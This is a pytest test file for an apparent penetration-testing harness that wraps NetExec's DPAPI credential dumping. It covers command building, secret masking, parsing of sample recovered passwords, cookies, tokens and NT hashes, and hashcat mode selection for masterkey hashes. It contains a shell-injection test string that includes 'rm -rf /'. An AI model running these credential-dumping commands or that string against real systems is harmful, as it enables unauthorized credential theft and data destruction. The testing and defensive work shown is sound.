"""tools/dpapi.py: the per-mode argv, the secret masking + injection guard, and the parser against
the exact NetExec DPAPI output lines verified in the runner image."""

from __future__ import annotations

import pytest

from turboharness.loot_parsers import hashcat_mode, identify_hash
from turboharness.tools import dpapi as d


def _req(**kw):
    base = dict(host="10.0.0.5", username="jdoe", domain="corp.example", password="P@ss!")
    base.update(kw)
    return d.DpapiRequest(**base)


# -- argv ---------------------------------------------------------------------------------------

def test_secrets_argv_is_dpapi_flag():
    argv = d.build_argv(_req(mode="secrets"), mask=True)
    assert argv[:4] == ["nxc", "smb", "10.0.0.5", "-u"]
    assert "--dpapi" in argv and "-d" in argv and "corp.example" in argv
    assert "-M" not in argv


def test_secrets_argv_appends_cookies_and_nosystem():
    argv = d.build_argv(_req(mode="secrets", cookies=True, nosystem=True))
    i = argv.index("--dpapi")
    assert argv[i:i + 3] == ["--dpapi", "cookies", "nosystem"]


def test_masterkey_hash_argv_is_the_module():
    argv = d.build_argv(_req(mode="masterkey_hash"))
    assert argv[-2:] == ["-M", "dpapi_hash"] and "--dpapi" not in argv


def test_local_auth_drops_domain_for_the_sam_login():
    argv = d.build_argv(_req(domain=None, local_auth=True))
    assert "--local-auth" in argv and "-d" not in argv


def test_hash_and_aes_logins():
    assert "-H" in d.build_argv(_req(password=None, nt_hash="a" * 32))
    assert "--aesKey" in d.build_argv(_req(password=None, aes_key="b" * 64))


# -- masking + guard ----------------------------------------------------------------------------

def test_mask_stars_the_secret_everywhere():
    r = _req(password="SuperSecret!")
    assert "SuperSecret!" not in d.render_command(r) and "********" in d.render_command(r)
    assert "SuperSecret!" not in " ".join(d.build_argv(r, mask=True))


def test_secret_with_metacharacters_stays_one_argv_element():
    # the security property: the secret is one argv element (shell-free exec), never a shell string,
    # so metacharacters cannot inject -- it is exempt from the structural guard, verbatim.
    evil = "a; rm -rf / `id` && :"
    argv = d.build_argv(_req(password=evil))
    assert evil in argv  # present as a single element, not split, not interpreted
    assert argv.count(evil) == 1


# -- validation ---------------------------------------------------------------------------------

def test_exactly_one_secret():
    with pytest.raises(ValueError):
        _req(nt_hash="a" * 32)  # password + nt_hash both set
    with pytest.raises(ValueError):
        d.DpapiRequest(host="10.0.0.5", username="j", domain="corp.example")  # none


def test_domain_or_local_auth_required():
    with pytest.raises(ValueError):
        d.DpapiRequest(host="10.0.0.5", username="j", password="p")  # no domain, not local


def test_cookies_only_on_secrets_mode():
    with pytest.raises(ValueError):
        _req(mode="masterkey_hash", cookies=True)


def test_host_must_be_ip():
    with pytest.raises(ValueError):
        _req(host="dc01.corp.example")


# -- parser (against the verified nxc output lines) ---------------------------------------------

_SECRETS_OUT = """\
SMB         10.0.0.5        445    WS01             [*] Windows 10
SMB         10.0.0.5        445    WS01             [+] corp.example\\jdoe (Pwn3d!)
SMB         10.0.0.5        445    WS01             [jdoe][CREDENTIAL] LegacyGeneric:target=svc.example - svc_app:S3cr3tP@ss
SMB         10.0.0.5        445    WS01             dpapi_machinekey:0a1b2c3d4e5f
SMB         10.0.0.5        445    WS01             dpapi_userkey:aabbccddeeff
SMB         10.0.0.5        445    WS01             GMSA ID: gmsa_svc$           NTLM: ffeeddccbbaa99887766554433221100
"""

_MKHASH_OUT = """\
SMB         10.0.0.5        445    WS01             [+] corp.example\\jdoe (Pwn3d!)
SMB         10.0.0.5        445    WS01             jdoe:$DPAPImk$2*1*S-1-5-21-1-2-3-1104*aes256*sha512*8000*0011223344556677*1864*0123456789abcdef
"""


def test_parse_recovered_credential():
    rows = d.parse_dpapi(_SECRETS_OUT)
    cred = [r for r in rows if r["kind"] == "credential"]
    assert len(cred) == 1
    assert cred[0]["account"] == "svc_app" and cred[0]["secret"] == "S3cr3tP@ss"
    assert cred[0]["tag"] == "CREDENTIAL" and cred[0]["winuser"] == "jdoe"
    assert cred[0]["target"] == "LegacyGeneric:target=svc.example"


def test_parse_system_keys_and_gmsa():
    rows = d.parse_dpapi(_SECRETS_OUT)
    keys = {r["which"]: r["key"] for r in rows if r["kind"] == "dpapi_systemkey"}
    assert keys == {"machinekey": "0a1b2c3d4e5f", "userkey": "aabbccddeeff"}
    gmsa = [r for r in rows if r["kind"] == "gmsa_nt"]
    assert gmsa and gmsa[0]["account"] == "gmsa_svc$"
    assert gmsa[0]["nt_hash"] == "ffeeddccbbaa99887766554433221100"


def test_parse_masterkey_hash():
    rows = d.parse_dpapi(_MKHASH_OUT)
    mk = [r for r in rows if r["kind"] == "masterkey_hash"]
    assert len(mk) == 1 and mk[0]["account"] == "jdoe"
    assert mk[0]["hash"].startswith("$DPAPImk$2*1*S-1-5-21-1-2-3-1104*aes256")


def test_every_secret_line_nxc_prints_is_read():
    """One line per f-string in nxc/helpers/dpapi.py, written exactly as nxc writes it (each behind
    nxc's four-column prefix). Four of these shapes were dropped before -- the refresh tokens, the
    Firefox cookie shape, and all three SCCM lines -- and the login line nxc prints for the account
    we typed must never be mistaken for something that was recovered."""
    lines = [
        r"[WIN10\jdoe][CREDENTIAL] LegacyGeneric:target=svc - jdoe:S3cr3t - P@ss",  # a " - " inside the secret
        r"[WIN10\jdoe][CHROME] https://intranet.corp/login - bob:Passw0rd!",
        r"[WIN10\jdoe][CHROME] - alice:No-Url-Pw",                # no URL: nxc writes a lone "-"
        r"[WIN10\jdoe][CHROME] Google Refresh Token: web:1//0gABC-TOKEN",
        r"[WIN10\jdoe][CHROME] intranet.corp/ - ASPSESSIONID:QWERTY1234",
        r"[WIN10\jdoe][IEX] https://portal.corp/sso - - carol:Vault-Pw",  # the vault shape: a second " - "
        r"[WIN10\jdoe][FIREFOX] https://portal.corp - dave:Summer2026!",
        r"[WIN10\jdoe][FIREFOX] portal.corp/ session:XYZ987",
        r"[NAA Account] CORP\svc_naa:S3cret-NAA-Pw",
        r"[Task sequences secret] SuperSecretValue42",
        r"[Collection Variable] AdminPassword:Pr0d-Pw-123",
        r"[+] corp.example\Administrator:P@ss! (Pwn3d!)",          # nxc echoing OUR login
    ]
    prefix = "SMB         10.0.0.5        445    WS01             "
    rows = d.parse_dpapi("\n".join(prefix + line for line in lines))

    def who(r):
        return r.get("account") or r.get("name") or r.get("service") or r["tag"]

    assert [(r["kind"], who(r)) for r in rows] == [
        ("credential", "jdoe"), ("credential", "bob"), ("credential", "alice"), ("token", "web"),
        ("cookie", "ASPSESSIONID"), ("credential", "carol"), ("credential", "dave"), ("cookie", "session"),
        ("credential", "CORP\\svc_naa"), ("secret", "Task sequences secret"), ("variable", "AdminPassword")]
    by = {(r["kind"], who(r)): r for r in rows}
    assert by["credential", "jdoe"]["secret"] == "S3cr3t - P@ss"
    assert by["credential", "jdoe"]["target"] == "LegacyGeneric:target=svc"
    assert by["credential", "bob"]["target"] == "https://intranet.corp/login"
    assert by["credential", "bob"]["winuser"] == "WIN10\\jdoe"
    assert by["credential", "alice"]["target"] == ""
    assert by["credential", "carol"]["target"] == "https://portal.corp/sso"
    assert by["credential", "carol"]["secret"] == "Vault-Pw"
    assert by["token", "web"]["token"] == "1//0gABC-TOKEN"
    assert by["cookie", "ASPSESSIONID"]["target"] == "intranet.corp/" and by["cookie", "ASPSESSIONID"]["secret"] == "QWERTY1234"
    assert by["cookie", "session"]["secret"] == "XYZ987"
    assert by["secret", "Task sequences secret"]["secret"] == "SuperSecretValue42"
    assert by["variable", "AdminPassword"]["value"] == "Pr0d-Pw-123"


def _masterkey(version: int, context: int) -> str:
    """One row as dploot writes it (dploot/lib/masterkey.py generate_hash): the format version is 1
    with a 208-hex-char des3/sha1 masterkey and 2 with a 288-hex-char aes256/sha512 one."""
    tail = "des3*sha1*14400*aa*208*" + "ab" * 104 if version == 1 else "aes256*sha512*1*bb*288*" + "cd" * 144
    return f"$DPAPImk${version}*{context}*S-1-5-21-1-2-3-1104*{tail}"


@pytest.mark.parametrize("version", [1, 2])
def test_masterkey_rows_get_the_mode_hashcat_selects_by_context(version):
    """dploot writes three rows per masterkey (contexts 1, 2, 3). hashcat takes both format versions
    in both modes and selects the MODE by the context: 15300 refuses any context but 1 and 2, 15310
    any but 3 (its parsers, module_15300.c and module_15310.c, alike in 6.2.6 and 8.1.0). Keyed on
    the first field instead, two rows in three got a mode that refuses them."""
    kinds = [identify_hash(_masterkey(version, c))[0] for c in (1, 2, 3)]
    assert kinds == ["dpapimk_ctx12", "dpapimk_ctx12", "dpapimk_ctx3"]
    assert [hashcat_mode(kind) for kind in kinds] == [15300, 15300, 15310]
    assert identify_hash(_masterkey(version, 1))[1] == "S-1-5-21-1-2-3-1104"  # the account, for the depot


def test_a_masterkey_row_hashcat_has_no_mode_for_is_not_exported_for_cracking():
    assert hashcat_mode(identify_hash(_masterkey(1, 4))[0]) is None
    # the names used before: still resolve, so items stored with them export with the same modes
    assert hashcat_mode("dpapimk_v1") == 15300 and hashcat_mode("dpapimk_v2") == 15310


def test_spec_round_trip_builds_request():
    spec = d.DpapiSpec(host="10.0.0.5", username="jdoe", domain="corp.example",
                       mode="masterkey_hash", credential_id="loot-1")
    req = spec.to_request(password="P@ss!")
    assert req.mode is d.Mode.masterkey_hash and "-M" in d.build_argv(req)
